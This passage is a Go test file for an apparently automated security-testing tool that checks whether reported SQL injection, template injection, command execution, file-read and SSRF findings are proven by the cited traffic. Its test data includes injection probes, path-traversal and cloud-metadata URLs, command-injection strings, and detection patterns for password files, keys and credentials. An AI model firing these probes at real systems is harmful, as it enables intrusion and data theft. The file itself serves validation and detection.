			{"complete", tc.class, impactRefuse, []citedExchange{cite("proof", tc.url, tc.status, tc.body)}},
			{"incomplete", tc.class, impactDoubt, []citedExchange{cite("proof", tc.url+long, tc.status, tc.body)}},
		})
	}
	// Nor is a finding confirmed with it.
	for _, tc := range []struct {
		class, url, body string
		status           int
	}{
		{"SQL injection", "https://app.test/a?q=1%27", sqlErr, 500},
		{"SSTI", "https://app.test/a?q=%7B%7B1234*4321%7D%7D", "Hello 5332114", 200},
		{"LFI", "https://app.test/a?q=../../etc/passwd", passwd, 200},
		{"SSRF", "https://app.test/a?q=http://169.254.169.254/", "ami-id\nhostname\n", 200},
	} {
		base := "https://app.test/a?q=bob"
		runImpactTests(t, []impactTest{
			{"complete", tc.class, impactShown, []citedExchange{cite("baseline", base, 200, "Hello bob"), cite("proof", tc.url, tc.status, tc.body)}},
			{"incomplete", tc.class, impactOK, []citedExchange{cite("baseline", base+long, 200, "Hello bob"), cite("proof", tc.url+long, tc.status, tc.body)}},
		})
	}
}

// The calculations and the markers that are looked for have a bound over all requests.
func TestImpactTokensAreBounded(t *testing.T) {
	t.Parallel()
	expressions := func(from, to int) (query string) {
		for i := from; i < to; i++ {
			query += fmt.Sprintf("&p%02d=%d*1000", i, 100+i)
		}
		return query
	}
	markers := func(from, to int) (query string) {
		for i := from; i < to; i++ {
			query += fmt.Sprintf("&p%02d=echo+marker%d", i, 100+i)
		}
		return query
	}
	const n = maxImpactTokens
	cited := func(sent func(from, to int) string, last int, shows string) []citedExchange {
		return []citedExchange{cite("supporting", "https://app.test/a?"+sent(0, last-1), 200, "x"), cite("proof", "https://app.test/b?"+sent(last-1, last), 200, shows)}
	}
	ids := func(n int) []citedExchange {
		return []citedExchange{cite("proof", "https://app.test/a?b=x+uid%3D0+gid%3D0+x", 200, strings.Repeat("uid=0 gid=0\n", n)+"uid=33 gid=33")}
	}
	runImpactTests(t, []impactTest{
		{"the most calculations", "SSTI", impactOK, cited(expressions, n, fmt.Sprint((100+n-1)*1000))},
		{"one calculation more", "SSTI", impactDoubt, cited(expressions, n+1, fmt.Sprint((100+n)*1000))},
		{"the output behind seven signs of the request", "RCE", impactOK, ids(7)},
		{"the output behind eight signs of the request", "RCE", impactDoubt, ids(8)},
		{"the most markers", "RCE", impactOK, cited(markers, n, fmt.Sprint("marker", 100+n-1))},
		{"one marker more", "RCE", impactDoubt, cited(markers, n+1, fmt.Sprint("marker", 100+n))},
	})
}

func TestSentExpressions(t *testing.T) {
	t.Parallel()
	for value, want := range map[string]string{
		"{12*345}": "{12*345} 4140", "#{12*345}": "#{12*345} 4140", "*{12*345}": "*{12*345} 4140", "@{12*345}": "@{12*345} 4140",
		"@(12*345)": "@(12*345) 4140", "$((12*345))": "$((12*345)) 4140", "(12*345)": " 4140", "{{12*345 -}}": "{{12*345 -}} 4140", "{{- 7*'7' -}}": "{{- 7*'7' -}} 7777777",
		"{{- 1234*4321 -}}": "{{- 1234*4321 -}} 5332114", "<%- 1234*4321 %>": "<%- 1234*4321 %> 5332114", "{- 1234*4321 }": "",
		"{{5*99999}}": "{{5*99999}} weak 499995", "{{99999*5}}": "{{99999*5}} weak 499995", "10*99": " weak 990", "10*100": " 1000", "9000+999": " weak 9999", "9000+1000": " 10000",
		"3*45*67": "", "12*34*(5)": "", "12*34*x": " weak 408", "3+12*345": "", "10%12*345": "", "123456789*12": " 1481481468", "12*1234567890": "",
		`7*"7"`: " 7777777", "{{2*'ab'}}": "{{2*'ab'}} weak abab", "3*'ab'": " ababab", "2*'abcdef'": " abcdefabcdef", "5*'a'": " weak aaaaa", "1*'abcdef'": " weak abcdef",
		"'abc' 'def'": " abcdef", "'abc'+'def'": " abcdef", "'abc'.'def'": " abcdef", "'abc'~'def'": " abcdef", "'abc'&'def'": " abcdef", `"abc"||'def'`: " abcdef", "'abc','def'": "", "'ab'||'cde'": "",
		"{{1234*4321}}": "{{1234*4321}} 5332114", "${ 12 * 345 }": "${ 12 * 345 } 4140", "1234*4321": " 5332114",
		"<%= 99999+1 %>": "<%= 99999+1 %> weak 100000", "99999+11": " 100010", "10000+11": " 10011", "{{1234*4321": " 5332114", "200000-11": " weak 199989", "{{200000-11}}": "{{200000-11}} 199989",
		"3*'Ab'": " AbAbAb", `3*"Ab"`: " AbAbAb", "7 {{7*'7'}}": "{{7*'7'}} 7777777",
		"'Ab_1'+'cD_2'": " Ab_1cD_2", `"Ab_1"+"cD_2"`: " Ab_1cD_2", "abc {{'abc'+'def'}}": "{{'abc'+'def'}} abcdef",
		"{{x}} 12*345}}": " 4140", "{{12*345 x}}": " 4140", "12*123456789": " 1481481468", "1234567890*12": "", "{{20000-10000}}": "{{20000-10000}} 10000",
		"12*345.": " 4140", "12*34.5": "", "12*345+0": "", "12*345+9": "",
		"{{7*7}}": "{{7*7}} weak 49", "12*12": " weak 144", "{{7*'7'}}": "{{7*'7'}} 7777777", "'abc'||'defg'": " abcdefg",
		"2024-10-11": "", "10.0.0.1": "", "3*4*5": "", "1.5*2222": "", "12345678901*22": "", "'ab' 'cd'": "", "plain": "",
	} {
		got := ""
		for _, e := range sentExpressions(value) {
			if got != "" {
				t.Errorf("%q holds more than one expression", value)
			}
			if got = e.wrapped + " "; len(e.results) > 0 {
				got += e.results[0]
			} else {
				got += "weak " + e.weak[0]
			}
		}
		if got != want {
			t.Errorf("%q: %q, want %q", value, got, want)
		}
	}
}

// A text of digits can be read as a number, and one value holds a bounded number
// of calculations.
func TestSentExpressionNumbers(t *testing.T) {
	t.Parallel()
	for value, want := range map[string]string{"7*'12'": "84", `7*"12"`: "84", "2*'123456789'": "246913578", "2*'1234567890'": "", "7*'ab'": ""} {
		if got := strings.Join(sentExpressions(value)[0].weak, " "); got != want {
			t.Errorf("%s: %q, want %q", value, got, want)
		}
	}
	for value, most := range map[string]int{"12*34 ": 16, "7*'7' ": 4, "'abc'+'def' ": 4} {
		if got := len(sentExpressions(strings.Repeat(value, 20))); got != most {
			t.Errorf("%s: %d calculations", value, got)
		}
	}
}

// A page can write the result with any of the usual separators.
func TestImpactGroupedResult(t *testing.T) {
	t.Parallel()
	base := cite("baseline", "https://app.test/hello?name=bob", 200, "Hello bob")
	for _, sep := range []string{",", ".", " ", "'", "\u00a0", "\u202f", "\u2019"} {
		v := judgeSSTI([]citedExchange{base, cite("proof", "https://app.test/hello?name=%7B%7B1234*4321%7D%7D", 200, "Hello 5"+sep+"332"+sep+"114")}, false)
		if !v.shown {
			t.Errorf("%q between the digits: %+v", sep, v)
		}
	}
	if v := judgeSSTI([]citedExchange{base, cite("proof", "https://app.test/hello?name=%7B%7B1234*321%7D%7D", 200, "Hello 396,114")}, false); !v.shown {
		t.Errorf("two groups of three digits: %+v", v)
	}
}

func TestStandsIn(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		text string
		want bool
	}{{"49", true}, {"a49b", true}, {"149", false}, {"491", false}, {"149 49", true}, {"491 49", true}, {"", false}, {"4", false}} {
		if got := standsIn(tc.text, "49", isDigit); got != tc.want {
			t.Errorf("49 in %q: %v", tc.text, got)
		}
	}
	if !standsIn("1aaa", "aa", isDigit) || standsIn("a", "", isDigit) || !standsIn("49a", "49", isDigit) || standsIn("49a", "49", isWordByte) || standsIn("Z49", "49", isWordByte) || standsIn("A49", "49", isWordByte) || standsIn("49z", "49", isWordByte) || standsIn("049", "49", isWordByte) || !standsIn("_49_", "49", isWordByte) {
		t.Error("the bytes that may touch a text")
	}
}

// Every form of a sign is recognised, and what only resembles it is not.
func TestImpactSigns(t *testing.T) {
	t.Parallel()
	prints := func(value string) bool {
		m := printedMarkers(value)
		return len(m) == 1 && slices.Contains([]string{"kq7wz3m", "Kq7_wz-3m", "kq7wz"}, m[0].marker)
	}
	for name, tc := range map[string]struct {
		in      func(string) bool
		yes, no []string
	}{
		"delay": {impactDelayRe.MatchString,
			[]string{"SLEEP(5)", "waitfor  delay '0:0:5'", "benchmark (9,1)", "dbms_pipe.x", "dbms_lock.x", "dbms_session.x", "randomblob(9)", "generate_series(1,9)", "ping -c 5 x", "ping$IFS-c", "timeout 5"},
			[]string{"waitfor me", "benchmark", "dbms_output.x", "mapping 1", "ping", "shoes"}},
		"SQL": {impactSQLRe.MatchString,
			[]string{"1'", `1"`, "1\x60", `1\`, "1;", "1(", "1--", "1/*", "1 union select 2", "1 union all select 2", "1 order by 2", "1 and 2", "1 or 2", "1 xor 2", "1 having 2", "1 or a=b", "1 or a<b", "1 or a>b", "1 or a = b"},
			[]string{"chair", "union square", "1 reunion select", "order by name", "salt and pepper", "band 2", "1-1", "union selected", "reorder by 2"}},
		"condition": {impactSQLConditionRe.MatchString,
			[]string{"1 and a=b", "1 or a<b", "1 xor a>b", "not a like b", "1 having a between b", "where a in b", "when a is b", "if exists b", "iif a rlike b", "case a regexp b", "1||2", "1&&2", "1 or 2"},
			[]string{"chair", "a=b", "salt and pepper", "band a=b", "1 or a likes b", "organic=b", "a or unlike b"}},
		"whole statement": {impactStatementRe.MatchString,
			[]string{" select 1", "WITH a", "insert into", "update a", "delete from", "show tables", "explain a", "-- x\nselect 1", "sql/select 1'"},
			[]string{"selected", "shower", "herewith 1", "preselect 1", "1'"}},
		"value of the database": {impactSelectRe.MatchString,
			[]string{"1' or (SELECT 1)", "1-convert(int,db_name())", "exp(~(user()))"},
			[]string{"selected", "preselect", "1' or 1=1", "Mozilla/5.0 (X11; Linux x86_64)"}},
		"statement": {impactSQLActsRe.MatchString,
			[]string{";insert", "; update", ";delete", ";exec x", ";execute x", ";create", ";drop", ";alter", ";copy", ";call", ";declare", ";select 1", "load_file(1)", "outfile 1", "dumpfile 1", "utl_http.request", "xp_dirtree", "dblink(1)", "dblink_connect(1)", "httpuritype(1)"},
			[]string{"insert into x", ";chair", ";selected", "outfiles", "blob_file", "unload_file(1)"}},
		"database version": {impactSQLVersionRe.in,
			[]string{"10.11.6-MariaDB", "10.4.2-log-MariaDB", "PostgreSQL 16.2 on x86_64", "PostgreSQL 16 on x", "Microsoft SQL Server 2019", "10.4.2-log.1-MariaDB"},
			[]string{"8.0.36", "PostgreSQL 16", "PostgreSQL x on y", "Microsoft SQL Server Express", "MariaDB 10.11.6"}},
		"asked for a version": {impactAskVersionRe.MatchString, []string{"@@global.x", "VERSION()"}, []string{"verse", "a@b"}},
		"literal of a UNION":  {func(v string) bool { return len(unionMarkers("union select "+v)) == 1 }, []string{"'Ab_1-x'", `"Ab_1-x"`}, []string{"'abcde'", "abcdef"}},
		"UNION":               {impactUnionRe.MatchString, []string{"UNION SELECT 1", "union all\nselect 1", "union/**/select 1"}, []string{"reunion select", "union selected", "select union", "unions select 1", "union preselect 1"}},
		"template":            {impactTemplateRe.MatchString, []string{"{{", "${", "#{", "*{", "@{", "<%", "@(", "{%", "[["}, []string{"{", "$(", "<a", "[a"}},
		"engine": {impactEngineRe.in,
			[]string{"<Config {", "<class 'str'>", "<module 'os'>", "<built-in function x>", "<bound method X>", "java.lang.Runtime"},
			[]string{"<p class ", "Config {", "java.lang.x", "ajava.lang.Runtime"}},
		"command": {impactCommandRe.in,
			[]string{"uid=33(www-data) gid=33(www-data)", "uid=0 gid=0", "Linux web 5.15.0-91 #1 x86_64 GNU/Linux", "Microsoft Windows [Version 10.0.1]", `nt authority\system`, "Volume Serial Number is 1", "Windows IP Configuration",
				"a\ndrwxr-xr-x 2 root", "-rw-r--r--. 1 root", "root:x:0:0:root", "PHP Version 8.2.1", "PHP Version </td><td>8.2", "drwxrwxrwx 2 root", "dr-x------ 2 root"},
			[]string{"uid=a gid=1", "Linux 5.15 GNU/Linux", "Microsoft Windows [Version x]", "nt authority", "a drwxr-xr-x 2 root", "root:x:1:1:", "PHP Version unknown", "xroot", "uid=1(a b) gid=1", "uid=1(a)b) gid=1", `xnt authority\system`, "root:a:b:0:0:", "root:x\ny:0:0:"}},
		"account": {impactAccountRe.in,
			[]string{"www-data", "nobody", "a\n apache \n", "nginx", "root", "daemon", "tomcat", `iis apppool\site`, "node", "app", "appuser", "user", "ubuntu", "debian", "ec2-user", "postgres", "mysql", "redis", "www", "httpd", "jenkins", "git", "nonroot", "admin", "service"},
			[]string{"root access", "the root", "administrator", "xnginx"}},
		"only a print": {impactOnlyPrintRe.MatchString,
			[]string{"echo kq7wz3m", "127.0.0.1;echo kq7wz3m", "1 && Echo 'kq7wz3m' #", `print("kq7wz3m")`, `\");console.log('kq7wz3m')//`, "|echo$IFS$9kq7wz3m;", "\necho kq7wz3m\n",
				"printf kq7wz3m", "puts 'kq7wz3m'", "1;Write-Output kq7wz3m", "1;Write-Host kq7wz3m", `println("kq7wz3m")`, "echo kq7wz3", "echo " + strings.Repeat("k7", 32), "echo+kq7_wz-3m", `echo \"kq7wz3m\"`},
			[]string{"id;echo kq7wz3m", "cat 1;echo kq7wz3m", "hostname.exe&echo kq7wz3m", "1;echo kq7wz3m;id", "1;echo kq7wz3m id", "1;echo kq7wz3m|sh", "1;echo kq7wz3m>a", "1;echo kq7wz3m$HOME", "echo kq7wz3m.concat(1)", "$(echo kq7wz3m)", "\x60echo kq7wz3m\x60", "<(echo kq7wz3m)", "1;sleep 2;echo kq7wz3m", "1;echo kq7wz",
				"\x60;echo kq7wz3m", "1>;echo kq7wz3m", "echo kq7wz3m;\x60", "echo kq7wz3m;$", "echo kq7wz3m;<", "echo kq7wz3m;>", "echo kq7wz3m;|",
				"$echo kq7wz3m", "<echo kq7wz3m"}},
		"printed marker": {prints,
			[]string{"echo kq7wz3m", "printf 'kq7wz3m'", `print("kq7wz3m")`, "puts 'kq7wz3m'", "Write-Output kq7wz3m", "Write-Host kq7wz3m", `System.out.println("kq7wz3m")`, "console.log('kq7wz3m')", "echo$IFS$9kq7wz3m", "echo${IFS}kq7wz3m", "echo+kq7wz3m", `echo \"kq7wz3m`, "echo Kq7_wz-3m"},
			[]string{"echo kq7wz", "echoes kq7wz3m", "kq7wz3m", "xecho kq7wz3m"}},
		"file": {impactFileRe.in,
			[]string{"root:x:0:0:root", "root:$6$a:19500:0:99999:7", "root:*:19500::99999:", "cm9vdDp4OjA6MDpy", "[boot loader]", "[mci extensions]", "; for 16-bit app support", "<?php echo", "PD9waH", "-----BEGIN PRIVATE KEY-----", "-----BEGIN RSA PRIVATE KEY-----",
				"PATH=/bin\x00", "HOME=/\x00", "HOSTNAME=a\x00", "PWD=/\x00", "USER=a\x00", "A=1\nAPP_KEY=a", "DB_PASSWORD=a", "SECRET_KEY=a", "AWS_SECRET_ACCESS_KEY=a", "<web-app>", "<web-app version", "<system.web>", "<connectionStrings>",
				"a\n127.0.0.1\tlocalhost", "Linux version 5.15.0", "a\nTgid:\t1", "PPid:\t1", "VmRSS:\t1"},
			[]string{"root:x:5:5:", "<?phpx", "BEGIN PUBLIC KEY-----", "PATH=/bin", "LANG=a\x00", "APP_KEY=", "x DB_PASSWORD=a", "<web-apps>", "x 127.0.0.1 localhost", "Linux version five", "Tgid: 1", "root:a:b:0:0:", "root:x\ny:0:0:", "PATH=a\nb\x00", "x Tgid:\t1"}},
		"whole file": {impactWholeFileRe.MatchString,
			[]string{passwd, "\r\nroot:*:0:0::/root:\r\n_apt:*:1:1:", "; for 16-bit app support\r\n[fonts]", "[boot loader]\r\ntimeout=30", "root:x:0:0:\nsystemd-network:x:1:1:"},
			[]string{"<pre>" + passwd, "a\n" + passwd, "root:x:0:0:root:/root:/bin/bash", "root:x:0:0:root\n\ndaemon:x:1:1:", "root:x:5:5:\na:x:1:1:", "xroot:x:0:0:\na:x:1:1:", "root:x:0:0:\na:x:b:c:", "; for 16-bit app support", "[boot loader]", "a ; for 16-bit app support\r\n[fonts]", "root:a:b:0:0:\na:x:1:1:", "root:x\ny:0:0:\na:x:1:1:", "root:x:0:0:\na:b:c:1:1:", "root:x:0:0:\na:x\ny:1:1:"}},
		"name of a whole file": {impactFileNameRe.MatchString, []string{"/etc/passwd", "WIN.INI", "boot.ini"}, []string{"/etc/shadow", "php.ini", "winxini"}},
		"outside": {impactOutsideRe.MatchString,
			[]string{"../a", `..\a`, "..%c0%afa", "a/..", "%2E%2Ea", "a%2fb", "a%5cb", "/etc/a", "/proc/a", "/sys/a", "/run/a", "/var/a", "/usr/a", "/opt/a", "/root/a", "/home/a", "/srv/a", "/app/a", `c:\a`, "C:/a", `\\a\b`,
				"file:a", "php:a", "phar:a", "zip:a", "data:a", "glob:a", "jar:a", "netdoc:a", "compress.zlib:a"},
			[]string{"a.txt", "a..b", "a/etc/b", "/images/a", "ab:/c", "http://x/a", `\a`, "profile:a", `a\\b`}},
		"no file": {impactNoFileRe.MatchString,
			[]string{"Not found", "no such file", "does not exist", "doesn't exist", "cannot find", "can't open", "could not read", "couldn't load", "unable to locate", "failed to open", "cannot be found", "invalid file", "bad path", "illegal name", "missing parameter", "Bad Request",
				"Forbidden", "access denied", "permission denied", "not allowed"},
			[]string{"found", "invalid coupon", "cannot wait", "exists", "denied"}},
		"opened": {impactReachRe.MatchString, []string{"failed to open stream", "open_basedir restriction", "Failed opening 'x'", "Permission denied", "Is a directory"}, []string{"opening", "failed to open", "denied"}},
		"internal": {impactInternalRe.in,
			[]string{`"AccessKeyId":`, `"SecretAccessKey" :`, `"access_token": "ya29.a`, "ami-id", "computeMetadata", `"azEnvironment":`, "SSH-2.0-x", "redis_version:7", "-ERR unknown command", "-ERR wrong number of arguments", `"lucene_version" :`, `"MinAPIVersion":`,
				`"kind":"PodList"`, `"kind": "APIVersions"`, `"kind":"NodeList"`, `"kind":"NamespaceList"`, "STAT version 1"},
			[]string{"AccessKeyId:", `"access_token":"abc" ya29.`, "salami-id", "-ERR busy", `"kind":"List"`, "SSH-2.0- x", "redis_version:x", "STAT version x", "ami-ids", "xcomputeMetadata", "computeMetadatax"}},
		"list of the metadata": {impactMetadataRe.MatchString,
			[]string{"ami-id\nhostname", "\nami-id\r\nblock-device-mapping/\r\nhostname\r\n"},
			[]string{"ami-id", "the ami-id\nhostname", "ami-id\nof the image", "<pre>ami-id\nhostname", "ami-id\nhostname\n</pre>", "ami-id hostname"}},
		"asks inside":    {asksInside, []string{"http://10.0.0.5/", "a http://x.test/ file:///etc/hosts", "//localhost/"}, []string{"http://x.test/", "10.0.0.5", "chair"}},
		"site of a test": {impactTestHostRe.MatchString, []string{"evil.example", "www.attacker.com", "a.b.malicious.test", "hacker.example.com"}, []string{"attacker.shops.com", "evil.github.io", "hacker-news.firebaseio.com", "notevil.com", "evil", "evil.com.example.com"}},
		"sent with a link": {impactLinkHeadRe.MatchString, []string{"Host", "user-agent", " Accept ", "Accept-Language", "Sec-Fetch-Mode", "Sec-CH-UA", "sec-ch-ua-platform", "Upgrade-Insecure-Requests", "Connection", "Cache-Control", "Pragma", "Sec-Fetch-Dest", "Sec-Fetch-User"},
			[]string{"Cookie", "Authorization", "Referer", "Origin", "Sec-Fetch-Site", "X-Forwarded-Host", "Forwarded", "X-Api-Key", "Hostname", "X-Accept"}},
		"address inside": {impactInsideRe.MatchString,
			[]string{"file:///etc/a", "http://localhost", "//localhost/a", "http://x.internal/", "http://127.0.0.1", "http://10.0.0.5:80/", "http://192.168.1.1", "http://169.254.169.254?a", "http://172.16.0.1", "http://172.20.0.1", "http://172.31.0.1", "http://0.0.0.0", "http://[::1]/", "gopher://127.0.0.1#a", "a1+b.c-d://127.0.0.1", "http://a1.b-c.internal", "http://172.30.0.1"},
			[]string{"http://172.15.0.1", "http://172.32.0.1", "http://11.0.0.1", "http://192.169.1.1", "http://127.0.0.1.x.test/", "http://localhost.x.test/", "http://127.0.0.1@x.test/", "http://127.0.0.1:80@x.test/", "http://x.test/localhost", "x.test", "http://x.test/?u=//127.0.0.1/"}},
		"calls out": {callsOut, []string{"a //x.test/a", "a //printer/a", "http://x.test", "a x.test b", "http://127.0.0.1/ http://x.test/", "a x1.test b", "a1file:///x", "a+file:///x", "a.file:///x", "a-file:///x"}, []string{"http://127.0.0.1/", "chair", "localhost", "10.0.0.5", "file:///etc/a", `SYSTEM "http://127.0.0.1"`, "'http://127.0.0.1'", "http://127.0.0.1</a>", "http://127.0.0.1>x", "user_table.name", "v1.ab2"}},
		"privilege": {impactPrivilegeRe.MatchString, []string{"Privilege", "permission", "scope", "role", "admin"}, []string{"denied"}},
		"payload":   {impactPayloadRe.MatchString, []string{"a b", "a'", "a/b"}, []string{"a_b-c.D9"}},
	} {
		for _, text := range tc.yes {
			if !tc.in(text) {
				t.Errorf("%s: %q is not recognised", name, text)
			}
		}
		for _, text := range tc.no {
			if tc.in(text) {
				t.Errorf("%s: %q is recognised", name, text)
			}
		}
	}
	if elf := (&impactCase{items: []*impactItem{{proof: true, citedExchange: cite("proof", "https://app.test/", 200, "\x7fELF\x02")}}}); !elf.file() {
		t.Error("a program is not recognised as a file")
	}
	const outside, inside = "//x.test ", "http://127.0.0.1:80/server-status "
	if !callsOut(strings.Repeat(inside, 31)+outside) || callsOut(strings.Repeat(inside, 32)+outside) ||
		!asksInside(strings.Repeat(outside, 31)+inside) || asksInside(strings.Repeat(outside, 32)+inside) {
		t.Error("the addresses of a value have no bound")
	}
	echo := sentMarker{command: "echo", marker: "kq7wz3m"}
	if standsAlone("echo"+strings.Repeat("-", 60)+echo.marker, echo) || !standsAlone("echo"+strings.Repeat("-", 61)+echo.marker, echo) {
		t.Error("the place of a command before its marker")
	}
}

type callbackRecorder struct {
	exchangeRecorder
	n     int
	err   error
	asked *int
}

func (r callbackRecorder) FindingCallbacks(context.Context, int64, traffic.AccessExchange) (int, error) {
	if r.asked != nil {
		*r.asked++
	}
	return r.n, r.err
}

func TestCheckFindingImpactReadsCallbacks(t *testing.T) {
	t.Parallel()
	login := cite("", "https://app.test/fetch?url=http%3A%2F%2F127.0.0.1%2F", 401, "Please log in").AccessExchange
	run := func(r FindingRecorder) string {
		ts := NewToolSet(nil, "worker")
		ts.SetFindingRecorder(r)
		return impactOutcome(t, "callbacks", ts.checkFindingImpact(t.Context(), db.RecordFindingInput{VulnClass: "SSRF", Name: "x"}, []db.TrafficRef{{TrafficID: "x-1", Role: "proof"}}))
	}
	x := exchangeRecorder{x: login}
	for name, tc := range map[string]struct {
		recorder FindingRecorder
		want     string
	}{
		"none":            {callbackRecorder{exchangeRecorder: x}, impactDoubt},
		"one":             {callbackRecorder{exchangeRecorder: x, n: 1}, impactOK},
		"read error":      {callbackRecorder{exchangeRecorder: x, err: errors.New("gone")}, impactDoubt},
		"cannot be asked": {x, impactDoubt},
	} {
		if got := run(tc.recorder); got != tc.want {
			t.Errorf("%s: %s, want %s", name, got, tc.want)
		}
	}
	for class, want := range map[string]int{"SQL injection": 1, "SSTI": 1, "RCE": 1, "LFI": 1, "SSRF": 1, "XXE": 1, "XSS": 0, "IDOR": 0, "JWT": 0, "Race condition": 0} {
		asked := 0
		ts := NewToolSet(nil, "worker")
		ts.SetFindingRecorder(callbackRecorder{exchangeRecorder: x, n: 1, asked: &asked})
		v := ts.checkFindingImpact(t.Context(), db.RecordFindingInput{VulnClass: class, Name: "x"}, []db.TrafficRef{{TrafficID: "x-1", Role: "proof"}})
		if asked != want || want == 1 && v != (impactVerdict{}) {
			t.Errorf("%s: %d callbacks read, %+v", class, asked, v)
		}
	}
}

func TestCheckFindingImpactBounds(t *testing.T) {
	t.Parallel()
	x := cite("", "https://app.test/items?id=1%27", 403, "Forbidden").AccessExchange
	run := func(x traffic.AccessExchange, refs int) string {
		ts := NewToolSet(nil, "worker")
		ts.SetFindingRecorder(exchangeRecorder{x: x})
		list := make([]db.TrafficRef, refs)
		for i := range list {
			list[i] = db.TrafficRef{TrafficID: "x-1", Role: "proof"}
		}
		return impactOutcome(t, "bounds", ts.checkFindingImpact(t.Context(), db.RecordFindingInput{VulnClass: "SQL injection", Name: "x"}, list))
	}
	large, largest, half, stream, sent, unanswered := x, x, x, x, x, x
	large.Answer.Body = []byte(strings.Repeat("a", maxImpactBytes+1))
	largest.Answer.Body, half.Answer.Body = large.Answer.Body[1:], large.Answer.Body[maxImpactBytes/2:]
	copy(largest.Answer.Body, "Forbidden ")
	sent.Body, unanswered.Answer.Status = large.Answer.Body, 0
	stream.Answer.Headers = []traffic.HARHeader{{Name: "Content-Type", Value: "text/event-stream"}}
	for name, got := range map[string]string{"one": run(x, 1), "the most": run(x, maxImpactRefs), "the largest": run(largest, 1)} {
		if got != impactRefuse {
			t.Errorf("%s: %s", name, got)
		}
	}
	for name, got := range map[string]string{"too many": run(x, maxImpactRefs+1), "too large": run(large, 1), "too large together": run(half, 2), "a request that is too large": run(sent, 1), "no answer": run(unanswered, 1), "a stream": run(stream, 1)} {
		if got != impactOK {
			t.Errorf("%s: %s", name, got)
		}
	}
	ts := NewToolSet(nil, "worker")
	ts.SetFindingRecorder(exchangeRecorder{x: x})
	if v := ts.checkFindingImpact(t.Context(), db.RecordFindingInput{VulnClass: "SQL injection", Name: "x"}, []db.TrafficRef{{TrafficID: "x-1", Role: "baseline"}}); !strings.Contains(v.doubt, "only a baseline") {
		t.Errorf("the role of the reference is lost: %+v", v)
	}
}

// The three outcomes on the way through report_finding.
func TestReportFindingImpactJudges(t *testing.T) {
	d := testDB(t)
	defer d.Close()
	ensureTestSecrets(t, d)
	task, err := d.CreateTask("impact judges", "fixture", nil, 0, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer func() {
		_, _ = d.DeleteFindingsByTask(task.ID)
		_ = d.DeleteTask(task.ID)
	}()
	previous := FindingTrafficBindingEnabled()
	SetFindingTrafficBindingEnabled(func() bool { return true })
	t.Cleanup(func() { SetFindingTrafficBindingEnabled(previous) })
	tr, err := openTestTraffic(t, t.TempDir(), "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer tr.Close()
	record := func(target, head, body string) string {
		t.Helper()
		id, err := tr.RecordWireExchange(traffic.WireExchange{TaskID: strconv.FormatInt(task.ID, 10), Method: "GET", URL: "https://app.test" + target,
			RequestHead: []byte("GET " + target + " HTTP/1.1\r\nHost: app.test\r\n\r\n"), ResponseHead: []byte("HTTP/1.1 " + head + "\r\n\r\n"), ResponseBody: []byte(body)})
		if err != nil {
			t.Fatal(err)
		}
		return id
	}
	ts := NewToolSet(d.Exploration(task.ExplorationID), "worker-1")
	ts.SetTaskID(task.ID)
	ts.SetFindingRecorder(evidence.New(d, tr, t.TempDir()))
	report := func(class, path, baseline, proof string) actool.Result {
		t.Helper()
		return callGuardTool(t, ts.addFinding(), fmt.Sprintf(`{"vulnclass":%q,"name":"%s on %s","severity":"high","summary":"GET https://app.test%s","counterevidence":"none","traffic_refs":[{"traffic_id":%q,"role":"baseline"},{"traffic_id":%q,"role":"proof"}]}`, class, class, path, path, baseline, proof))
	}

	base := record("/hello?name=bob", "200 OK", "Hello bob")
	literal := record("/hello?name=%7B%7B1234*4321%7D%7D", "200 OK", "Hello {{1234*4321}}")
	res := report("SSTI", "/hello", base, literal)
	if want := "template injection is claimed, but every cited answer repeats the expression as it was sent and none holds its result: " + literal + " is a 200."; !res.IsError || !strings.Contains(res.Flatten(), want) || len(findingNodes(t, ts)) != 0 {
		t.Fatalf("a literal expression: %s", res.Flatten())
	}

	res = report("RCE", "/ping", record("/ping?host=a", "200 OK", "pong"), record("/ping?host=a%3Bls", "200 OK", "pong pong"))
	if want := `"impact_check":"the cited exchanges do not show that a command ran. Cite an answer with its output`; res.IsError || !strings.Contains(res.Flatten(), want) || len(findingNodes(t, ts)) != 1 {
		t.Fatalf("an unproven command: %s", res.Flatten())
	}

	res = report("SSTI", "/hello", base, record("/hello?name=%7B%7B1234*4321%7D%7D", "200 OK", "Hello 5332114"))
	if res.IsError || strings.Contains(res.Flatten(), "impact_check") || !strings.Contains(res.Flatten(), `"evidence_status":"bound"`) || len(findingNodes(t, ts)) != 2 {
		t.Fatalf("a shown template injection: %s", res.Flatten())
	}
}
